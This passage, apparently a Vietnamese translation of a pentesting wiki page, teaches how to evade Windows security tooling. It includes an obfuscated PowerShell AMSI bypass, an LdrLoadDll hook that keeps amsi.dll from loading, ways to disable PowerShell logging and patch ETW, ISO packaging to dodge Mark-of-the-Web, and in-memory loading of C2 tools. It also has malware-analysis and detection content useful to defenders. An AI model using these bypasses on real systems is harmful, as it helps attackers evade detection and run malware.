      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Hãy nhớ rằng có lẽ cách này sẽ bị gắn cờ sau khi bài viết này được đăng, vì vậy bạn không nên công bố mã nếu mục tiêu của mình là tránh bị phát hiện.

**Vá bộ nhớ**

Kỹ thuật này ban đầu được phát hiện bởi [@RastaMouse](https://twitter.com/_RastaMouse/), và bao gồm việc tìm địa chỉ của hàm "AmsiScanBuffer" trong amsi.dll (chịu trách nhiệm quét đầu vào do người dùng cung cấp) rồi ghi đè hàm đó bằng các lệnh để trả về mã E_INVALIDARG; bằng cách này, kết quả quét thực tế sẽ trả về 0, được diễn giải là kết quả sạch.

> [!TIP]
> Vui lòng đọc [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/) để xem giải thích chi tiết hơn.

Ngoài ra còn nhiều kỹ thuật khác được dùng để vượt qua AMSI bằng PowerShell; hãy xem [**trang này**](basic-powershell-for-pentesters/index.html#amsi-bypass) và [**kho lưu trữ này**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) để tìm hiểu thêm.

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>Đánh tráo ScriptBlock PowerShell bằng các nút AST không khớp

Một `ScriptBlockAst` của PowerShell có thể kết hợp **phạm vi mã nguồn** của một khối đã phân tích cú pháp với **`EndBlock` có thể thực thi** của một khối khác.<sup>[[58]](#references)[[59]](#references)</sup> AMSI và Ghi nhật ký khối tập lệnh có thể nhận phạm vi lành tính trong khi PowerShell biên dịch các câu lệnh được thay thế.<sup>[[58]](#references)</sup> Khác với các bản vá `amsi.dll` ở trên, cách này không sửa đổi AMSI.<sup>[[58]](#references)</sup> Sự không khớp chỉ áp dụng cho khối tập lệnh được tạo thủ công, chứ không áp dụng cho các tập lệnh tiếp theo trong tiến trình.<sup>[[58]](#references)</sup>

Ví dụ vô hại sau đây tạo ra sự không khớp đó và gọi thực thi kết quả. Phạm vi mã cho biết `Hello`; khối kết thúc được sao chép thay vào đó sẽ chạy `World`.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

Các đoạn mã PowerShell đã công bố tạo `$sb` nhưng **không** gọi thực thi nó; cần có `& $sb` để minh họa sự không khớp trong ví dụ độc lập này. Phần khởi tạo `System.Net.WebClient` không được sử dụng của chúng không thuộc cơ chế AST.<sup>[[59]](#references)[[60]](#references)</sup> Ghi nhật ký khối tập lệnh có thể ghi lại văn bản gây hiểu lầm, nhưng ghi nhật ký mô-đun vẫn có thể để lộ các lệnh được thực thi.<sup>[[58]](#references)[[60]](#references)</sup> Đây không phải là cách vượt qua hoàn toàn việc ghi nhật ký. [Ví dụ riêng về mô-đun PowerShell và cách phân giải lệnh ghép](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) có các điều kiện tiên quyết khác.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>Chuyển hướng con trỏ quét AMSI COM thay vì vá `AmsiScanBuffer`

Một cách vượt qua khác chỉ tác động trong phạm vi tiến trình, không sửa đổi điểm vào `AmsiScanBuffer`. Trong trình tải .NET 64 bit được báo cáo, một đối tượng AMSI COM được tạo từ CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec`; `Marshal.GetIUnknownForObject()` trả về con trỏ giao diện, và khe vtable tại độ lệch `0x18` được dùng làm đích gọi hàm quét. Trình tải vá con trỏ gốc của `Console.Clear()` bằng một đoạn mã x64 ngắn, đổi mục vtable đó sang đoạn mã dưới `VirtualProtect()`, rồi khôi phục quyền bảo vệ trang ban đầu. Độ rộng con trỏ 64 bit và bố cục COM dự kiến đều là điều kiện tiên quyết; đây không phải độ lệch dùng chung cho mọi giao diện AMSI hoặc bản dựng tùy ý. Các giai đoạn được quan sát trước đó là [tải sidecar AppDomainManager đã ký](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) và [giải tuần tự hóa RESX](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Các byte đoạn mã được quan sát là `41 C7 00 01 00 00 00 33 C0 C3`: chúng ghi **1** vào con trỏ kết quả trong `r8` và trả về **0** trong `eax`. Vì vậy, tuyên bố được báo cáo rằng kết quả quét là `AMSI_RESULT_CLEAN` (0) đã đánh đồng giá trị trả về `S_OK` với enum đầu ra. Theo thứ tự `AMSI_RESULT` được tài liệu hóa, kết quả **1** là `AMSI_RESULT_NOT_DETECTED`; giá trị này vẫn thấp hơn ngưỡng phát hiện.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Chặn AMSI bằng cách ngăn amsi.dll tải (hook LdrLoadDll)

AMSI chỉ được khởi tạo sau khi `amsi.dll` được tải vào tiến trình hiện tại. Một cách vượt qua mạnh mẽ, không phụ thuộc ngôn ngữ, là đặt hook ở chế độ người dùng trên `ntdll!LdrLoadDll` để trả về lỗi khi mô-đun được yêu cầu là `amsi.dll`. Kết quả là AMSI không bao giờ được tải và tiến trình đó không thực hiện lượt quét nào.<sup>[[23]](#references)</sup>

Phác thảo cách triển khai (mã giả C/C++ x64):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Ghi chú
- Hoạt động với PowerShell, WScript/CScript và các trình tải tùy chỉnh (mọi thứ vốn sẽ tải AMSI).
- Kết hợp với việc đưa tập lệnh qua stdin (`PowerShell.exe -NoProfile -NonInteractive -Command -`) để tránh dấu vết lộ rõ từ dòng lệnh dài.
- Được thấy sử dụng trong các trình tải chạy qua LOLBins (ví dụ: `regsvr32` gọi `DllRegisterServer`).

Công cụ **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** cũng tạo tập lệnh để vượt qua AMSI.
Công cụ **[https://amsibypass.com/](https://amsibypass.com/)** cũng tạo tập lệnh để vượt qua AMSI bằng cách tránh chữ ký thông qua việc ngẫu nhiên hóa hàm do người dùng định nghĩa, biến và biểu thức ký tự, đồng thời áp dụng kiểu chữ hoa chữ thường ngẫu nhiên cho các từ khóa PowerShell để tránh bị nhận diện bằng chữ ký.

**Xóa chữ ký bị phát hiện**

Bạn có thể dùng một công cụ như **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** và **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** để xóa chữ ký AMSI được phát hiện khỏi bộ nhớ của tiến trình hiện tại. Công cụ này quét bộ nhớ của tiến trình hiện tại để tìm chữ ký AMSI, sau đó ghi đè chữ ký đó bằng các lệnh NOP, qua đó xóa chữ ký khỏi bộ nhớ.

**Các sản phẩm AV/EDR sử dụng AMSI**

Bạn có thể tìm danh sách các sản phẩm AV/EDR sử dụng AMSI tại **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**Sử dụng PowerShell phiên bản 2**
Nếu dùng PowerShell phiên bản 2, AMSI sẽ không được tải, vì vậy bạn có thể chạy tập lệnh mà không bị AMSI quét. Bạn có thể thực hiện như sau:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>Ghi nhật ký PS

Ghi nhật ký PowerShell là tính năng cho phép ghi lại tất cả các lệnh PowerShell được thực thi trên hệ thống. Tính năng này có thể hữu ích cho mục đích kiểm tra và khắc phục sự cố, nhưng cũng có thể gây **khó khăn cho những kẻ tấn công muốn né tránh bị phát hiện**.

Để vượt qua tính năng ghi nhật ký PowerShell, bạn có thể sử dụng các kỹ thuật sau:

- **Tắt tính năng ghi bản chép lời và ghi nhật ký mô-đun của PowerShell**: Bạn có thể dùng công cụ như [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) cho mục đích này.
- **Sử dụng PowerShell phiên bản 2**: Nếu dùng PowerShell phiên bản 2, AMSI sẽ không được tải, vì vậy bạn có thể chạy tập lệnh mà không bị AMSI quét. Bạn có thể thực hiện như sau: `powershell.exe -version 2`
- **Sử dụng phiên PowerShell không được quản lý**: Dùng [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) để lưu trữ PowerShell mà không khởi chạy `powershell.exe` (cách tiếp cận được dùng bởi `powerpick` của Cobalt Strike). Cách này né tránh các biện pháp kiểm soát gắn riêng với tiến trình `powershell.exe`, nhưng bản thân nó không vô hiệu hóa AMSI, Script Block Logging hay mọi biện pháp bảo vệ PowerShell khác; phạm vi bảo vệ tùy thuộc vào môi trường chạy và cách triển khai máy chủ.


## <span class="translation-source-anchor" id="obfuscation"></span>Làm rối mã

> [!TIP]
> Một số kỹ thuật làm rối mã dựa vào việc mã hóa dữ liệu, làm tăng entropy của tệp nhị phân và khiến các hệ thống AV, EDR dễ phát hiện hơn. Hãy thận trọng; có thể chỉ mã hóa những phần cụ thể trong mã nhạy cảm hoặc cần được ẩn đi.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Giải làm rối các tệp nhị phân .NET được ConfuserEx bảo vệ

Khi phân tích phần mềm độc hại sử dụng ConfuserEx 2 (hoặc các nhánh thương mại), thường sẽ gặp nhiều lớp bảo vệ ngăn cản trình dịch ngược và môi trường hộp cát.  Quy trình dưới đây đáng tin cậy trong việc **khôi phục IL gần như nguyên bản** , sau đó có thể dịch ngược thành C# bằng các công cụ như dnSpy hoặc ILSpy.<sup>[[10]](#references)</sup>

1.  Gỡ bỏ cơ chế chống giả mạo – ConfuserEx mã hóa mọi *phần thân phương thức* rồi giải mã chúng bên trong hàm khởi tạo tĩnh của *mô-đun* (`<Module>.cctor`).  Cơ chế này cũng sửa tổng kiểm tra PE, khiến mọi thay đổi đều làm tệp nhị phân bị lỗi.  Dùng **AntiTamperKiller** để xác định các bảng siêu dữ liệu đã mã hóa, khôi phục các khóa XOR và ghi lại một assembly sạch:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   Kết quả chứa 6 tham số chống giả mạo (`key0-key3`, `nameHash`, `internKey`), có thể hữu ích khi xây dựng trình giải đóng gói của riêng bạn.

2.  Khôi phục ký hiệu / luồng điều khiển – đưa tệp *sạch* vào **de4dot-cex** (một nhánh của de4dot có hỗ trợ ConfuserEx).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Cờ:
     • `-p crx` – chọn cấu hình ConfuserEx 2
     • de4dot sẽ hoàn tác việc làm phẳng luồng điều khiển, khôi phục không gian tên, lớp và tên biến ban đầu, đồng thời giải mã các chuỗi hằng.

3.  Loại bỏ lời gọi proxy – ConfuserEx thay các lời gọi phương thức trực tiếp bằng những trình bao bọc nhẹ (còn gọi là *lời gọi proxy*) để tiếp tục cản trở việc dịch ngược. Xóa chúng bằng **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Sau bước này, bạn sẽ thấy các API .NET thông thường như `Convert.FromBase64String` hoặc `AES.Create()` thay vì các hàm bao khó hiểu (`Class8.smethod_10`, …).

4.  Dọn dẹp thủ công – chạy tệp nhị phân thu được trong dnSpy, tìm các khối Base64 lớn hoặc chỗ sử dụng `RijndaelManaged`/`TripleDESCryptoServiceProvider` để xác định payload *thực* . Thông thường, mã độc lưu payload dưới dạng mảng byte mã hóa TLV được khởi tạo bên trong `<Module>.byte_0`.

Chuỗi thao tác trên khôi phục luồng thực thi **mà không** cần chạy mẫu độc hại – hữu ích khi làm việc trên máy trạm ngoại tuyến.

> 🛈 ConfuserEx tạo một thuộc tính tùy chỉnh có tên `ConfusedByAttribute`, có thể dùng làm IOC để tự động phân loại sơ bộ các mẫu.

#### <span class="translation-source-anchor" id="one-liner"></span>Một dòng lệnh
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: trình làm rối mã C#**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): Mục tiêu của dự án này là cung cấp một nhánh mã nguồn mở của bộ công cụ biên dịch [LLVM](http://www.llvm.org/), có khả năng tăng cường bảo mật phần mềm thông qua [làm rối mã](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) và chống giả mạo.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator minh họa cách sử dụng ngôn ngữ `C++11/14` để tạo mã đã làm rối ngay tại thời điểm biên dịch mà không cần công cụ bên ngoài và không phải sửa đổi trình biên dịch.
- [**obfy**](https://github.com/fritzone/obfy): Thêm một lớp các phép toán đã làm rối, được tạo bởi framework siêu lập trình mẫu C++, giúp gây khó khăn hơn đôi chút cho người muốn bẻ khóa ứng dụng.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz là một trình làm rối mã nhị phân x64 có khả năng làm rối nhiều loại tệp PE khác nhau, bao gồm: .exe, .dll, .sys
- [**metame**](https://github.com/a0rtega/metame): Metame là một engine mã biến hình đơn giản dành cho các tệp thực thi bất kỳ.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator là framework làm rối mã ở mức độ chi tiết cho các ngôn ngữ được LLVM hỗ trợ, sử dụng ROP (lập trình hướng về lệnh trả về). ROPfuscator làm rối chương trình ở cấp mã hợp ngữ bằng cách biến đổi các lệnh thông thường thành chuỗi ROP, phá vỡ cách hình dung tự nhiên của chúng ta về luồng điều khiển thông thường.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt là một công cụ mã hóa PE .NET được viết bằng Nim
- [**inceptor**](https://github.com/klezVirus/inceptor): Inceptor có thể chuyển đổi các tệp EXE/DLL hiện có thành shellcode rồi tải chúng

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>Tự che giấu theo từng hàm, có hỗ trợ của trình biên dịch LLVM

Thay vì chỉ che giấu toàn bộ implant khi nó ở trạng thái ngủ, một backend LLVM X86 đã sửa đổi có thể giữ các hàm được chọn ở trạng thái che XOR bất cứ khi nào chúng không hoạt động. PoC Function Peekaboo chọn các tên đã được gỡ rối chứa `REG_`, chèn các stub vào/ra độc lập với vị trí quanh mã máy cuối cùng, đồng thời tạo một trình xử lý che giấu dùng chung trong `.text`; chữ ký ở cấp mã nguồn và quy ước gọi hàm Windows x64 vẫn không thay đổi.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Biến đổi luồng điều khiển ở backend

Thao tác này nên được thực hiện sau bước chọn lệnh và tối ưu hóa, vì phép biến đổi phải bao quát **mọi lệnh trả về được phát ra** và biết chính xác bố cục x86. Một `MachineFunctionPass` chạy trước khi phát mã tìm `MachineInstr::isReturn()` cuối cùng, xóa nó để đường đi cuối cùng rơi tiếp vào phần kết thúc được nối thêm, rồi thay các lệnh trả về trước đó bằng `JMP_1 handler`. Giữ nguyên mọi thao tác tháo dỡ ngăn xếp/frame do trình biên dịch tạo ra trước mỗi lệnh trả về; chỉ chuyển hướng chính lệnh trả về đó.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` và `emitFunctionBodyEnd()` phát ra các đoạn mã phụ trợ cho từng hàm, còn `emitEndOfAsmFile()` phát ra trình xử lý. Các ký hiệu dùng chung giữa các giai đoạn phát mã cho phép nhánh ở phần mở đầu hướng đến phần kết thúc được phát ra sau đó; với một lệnh `je` gần được phát thủ công, hãy ghi `0F 84`, theo sau là biểu thức MC bốn byte `target - address_after_je`. Thay vào đó, có thể phát các lệnh gọi và nhảy đến trình xử lý dưới dạng đối tượng `MCInst` (`CALL64pcrel32` và `JMP_1`). Nếu không được chọn và không thay đổi gì, pass phải trả về `false`; PoC trả về `true` sai ở nhánh đó.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Siêu dữ liệu và khởi tạo trước CRT

PoC đặt một khóa XOR và các bản ghi 16 byte chứa con trỏ hàm được trình nạp xử lý tái định vị cùng độ dài lúc chạy trong `.funcmeta`. Mặc dù trường C có kiểu `uint32_t`, trình xử lý truy cập một QWORD tại độ lệch `+8` của bản ghi, lấy cả độ dài lẫn phần đệm, rồi tăng vị trí bản ghi thêm `0x10`. Tên section PE chỉ chiếm tám byte, vì vậy thao tác tra cứu lúc chạy sẽ thấy `.funcmet`. Một chương trình vá bên ngoài thêm một `.stub` có quyền thực thi, lưu RVA của điểm vào cũ trong stub và chuyển hướng `AddressOfEntryPoint`; stub PIC lấy địa chỉ cơ sở của ảnh từ `gs:[0x60]` → `[PEB+0x10]`, duyệt các mục nhập PE32+ để phân giải `VirtualProtect` đã được nhập sẵn, rồi chạy trước CRT.<sup>[[38]](#references)[[39]](#references)</sup>

Quá trình khởi tạo đặt một giá trị sentinel tại `gs:[0xE8]` và gọi mọi hàm trong siêu dữ liệu. Phần mở đầu luôn đọc được ghi lại điểm bắt đầu của hàm tại `gs:[0xF0]`, phát hiện giá trị sentinel và bỏ qua phần thân vẫn chưa được mã hóa. Sau đó, phần kết thúc dùng `call handler`; khi trình xử lý lưu 13 thanh ghi (dài `0x68` byte), địa chỉ trả về tại `[rsp+0x68]` chính là điểm kết thúc của hàm đã biến đổi, nên có thể ghi `end - start` vào bản ghi siêu dữ liệu tương ứng. Sau khi mọi phần thân đã được làm mờ, stub xóa giá trị sentinel rồi nhảy đến `ImageBase + original_entry_point_RVA`.<sup>[[38]](#references)[[39]](#references)</sup>

Trong một lần gọi bình thường, phần mở đầu gọi cùng trình xử lý đối xứng để giải mã phần thân. Luồng cuối cùng đi vào phần kết thúc được nối thêm, còn mọi lệnh trả về trước đó đều nhảy thẳng đến trình xử lý dùng chung. Phần kết thúc thông thường cũng dùng `jmp handler` thay vì `call`, vì vậy sau khi mã hóa lại, lệnh `ret` của trình xử lý lấy địa chỉ trả về của bên gọi ban đầu và giữ nguyên giá trị trả về của hàm trong `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Nguyên hàm làm mờ và các dấu hiệu phân tích

Trình xử lý tìm bản ghi hiện tại, bỏ qua phần mở đầu cố định có thể nhìn thấy (`0x46` byte trong bản dựng này), đổi quyền của phần còn lại thành `PAGE_EXECUTE_READWRITE`, XOR từng byte với byte thấp của khóa, rồi đặt quyền thành `PAGE_EXECUTE_READ`. Do đó, cùng một vòng lặp giải mã khi vào và mã hóa khi mỗi lần thoát bình thường.<sup>[[38]](#references)[[39]](#references)</sup>

Các dấu hiệu có độ tin cậy cao của thiết kế này gồm:<sup>[[38]](#references)[[39]](#references)</sup>

- điểm vào nằm trong một `.stub` có quyền thực thi và section `.funcmet` chứa khóa cùng các con trỏ `.text` đã được tái định vị;
- phân tích PEB, bảng nhập và bảng section trước CRT, sau đó gọi thông qua từng con trỏ siêu dữ liệu;
- các tiền tố PIC `call`/`pop` giống hệt nhau và nhiều vị trí trả về được chuyển hướng đến một trình xử lý duy nhất;
- ghi vào `gs:[0xE8]`, `gs:[0xF0]` và `gs:[0xF8]`, tiếp theo là các lần chuyển đổi `VirtualProtect` lặp lại và các thao tác XOR từng byte vào những trang thực thi được ánh xạ từ ảnh.

Đây là cách né tránh trình quét bộ nhớ, không phải biện pháp bảo vệ mật mã: tệp đã vá vẫn chứa phần thân nguyên bản ở dạng rõ, và trình gỡ lỗi có thể đặt điểm dừng tại `VirtualProtect` hoặc vòng lặp XOR rồi trích xuất hàm đang hoạt động. XOR một byte, siêu dữ liệu có thể đọc được và ranh giới `0x46` cố định cũng khiến việc khôi phục ngoại tuyến trở nên đơn giản.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Các vị trí TEB trong PoC là cục bộ theo luồng, nhưng các trang mã đã sửa đổi có phạm vi toàn tiến trình. Do đó, việc vào hàm đồng thời hoặc đệ quy có thể khiến các lệnh bị đảo trạng thái trong khi một lần gọi khác đang thực thi; ngoại lệ và các lần thoát không cục bộ cũng có thể bỏ qua bước mã hóa lại. Một triển khai vững chắc phải đồng bộ hóa các lần chuyển đổi, khôi phục đúng quyền bảo vệ được trả về qua `lpflOldProtect`, tránh độ dài stub được mã hóa cứng, kiểm tra cả các đường đi `call` lẫn `jmp` về căn chỉnh ngăn xếp x64, đồng thời gọi `FlushInstructionCache` sau khi ghi lại các byte thực thi. Microsoft nêu rõ rằng bên gọi chịu trách nhiệm đảm bảo tính nhất quán của bộ nhớ đệm lệnh khi mã thực thi bị sửa đổi.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen và MoTW

Có thể bạn đã thấy màn hình này khi tải xuống và chạy một số tệp thực thi từ internet.

Microsoft Defender SmartScreen là một cơ chế bảo mật nhằm bảo vệ người dùng cuối khỏi việc chạy các ứng dụng có khả năng độc hại.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen chủ yếu hoạt động dựa trên danh tiếng, nghĩa là những ứng dụng ít được tải xuống sẽ kích hoạt SmartScreen, qua đó cảnh báo và ngăn người dùng cuối chạy tệp (mặc dù vẫn có thể chạy tệp bằng cách nhấp vào Thông tin khác -> Vẫn chạy).

**MoTW** (Mark of The Web) là một [luồng dữ liệu thay thế NTFS](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) có tên Zone.Identifier, được tự động tạo khi tải tệp xuống từ internet cùng với URL nơi tải tệp xuống.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Kiểm tra ADS Zone.Identifier của một tệp tải xuống từ internet.</p></figcaption></figure>

> [!TIP]
> Lưu ý rằng các tệp thực thi được ký bằng chứng chỉ ký **đáng tin cậy** sẽ **không kích hoạt SmartScreen**.

Một cách rất hiệu quả để ngăn các tải trọng của bạn bị gắn Mark of The Web là đóng gói chúng trong một loại vùng chứa nào đó, chẳng hạn như ISO. Điều này là do Mark-of-the-Web (MOTW) **không thể** được áp dụng cho các ổ đĩa **không dùng NTFS** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) là công cụ đóng gói tải trọng vào các vùng chứa đầu ra để né tránh Mark-of-the-Web.

Ví dụ cách sử dụng:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Dưới đây là bản minh họa cách vượt qua SmartScreen bằng cách đóng gói tải trọng vào các tệp ISO với [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW) là một cơ chế ghi nhật ký mạnh mẽ trong Windows, cho phép ứng dụng và thành phần hệ thống **ghi nhật ký sự kiện**. Tuy nhiên, các sản phẩm bảo mật cũng có thể dùng cơ chế này để giám sát và phát hiện hoạt động độc hại.

Tương tự như cách AMSI bị vô hiệu hóa (vượt qua), cũng có thể khiến hàm **`EtwEventWrite`** của tiến trình không gian người dùng trả về ngay lập tức mà không ghi nhật ký sự kiện nào. Cách thực hiện là vá hàm trong bộ nhớ để hàm trả về ngay, qua đó vô hiệu hóa việc ghi nhật ký ETW cho tiến trình đó.

Bạn có thể tìm thêm thông tin tại **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) và [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>Phản chiếu assembly C#

Việc tải các tệp nhị phân C# vào bộ nhớ đã được biết đến từ khá lâu và vẫn là một cách rất hiệu quả để chạy các công cụ hậu khai thác mà không bị phần mềm diệt virus phát hiện.

Vì payload sẽ được tải trực tiếp vào bộ nhớ mà không cần truy cập đĩa, chúng ta chỉ cần lo việc vá AMSI cho toàn bộ tiến trình.

Hầu hết các framework C2 (sliver, Covenant, metasploit, CobaltStrike, Havoc, v.v.) đều đã hỗ trợ thực thi trực tiếp các assembly C# trong bộ nhớ, nhưng có nhiều cách khác nhau để thực hiện:

- **Tách nhánh\&Chạy**

Cách này bao gồm việc **khởi chạy một tiến trình hy sinh mới**, tiêm mã độc hậu khai thác vào tiến trình mới đó, thực thi mã độc rồi kết thúc tiến trình mới khi hoàn tất. Cách này có cả ưu điểm lẫn nhược điểm. Ưu điểm của phương pháp fork and run là việc thực thi diễn ra **bên ngoài** tiến trình implant Beacon của chúng ta. Điều đó có nghĩa là nếu có sự cố xảy ra trong hoạt động hậu khai thác hoặc bị phát hiện, **khả năng cao hơn nhiều** là **implant của chúng ta vẫn tồn tại.** Nhược điểm là **khả năng cao hơn** bạn sẽ bị phát hiện bởi **các cơ chế phát hiện hành vi**.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **Nội tuyến**

Cách này là tiêm mã độc hậu khai thác **vào chính tiến trình của nó**. Nhờ vậy, bạn có thể tránh phải tạo tiến trình mới và để AV quét tiến trình đó, nhưng nhược điểm là nếu xảy ra sự cố khi thực thi payload, **khả năng cao hơn nhiều** là bạn sẽ **mất beacon** do tiến trình có thể bị sập.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Nếu muốn tìm hiểu thêm về cách tải assembly C#, hãy xem bài viết này [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) và BOF InlineExecute-Assembly của họ ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

Bạn cũng có thể tải assembly C# **từ PowerShell**; hãy xem [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) và [video của S3cur3th1sSh1t](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Đóng gói lại các công cụ .NET thành WebAssembly bằng NativeAOT (WasmForge)

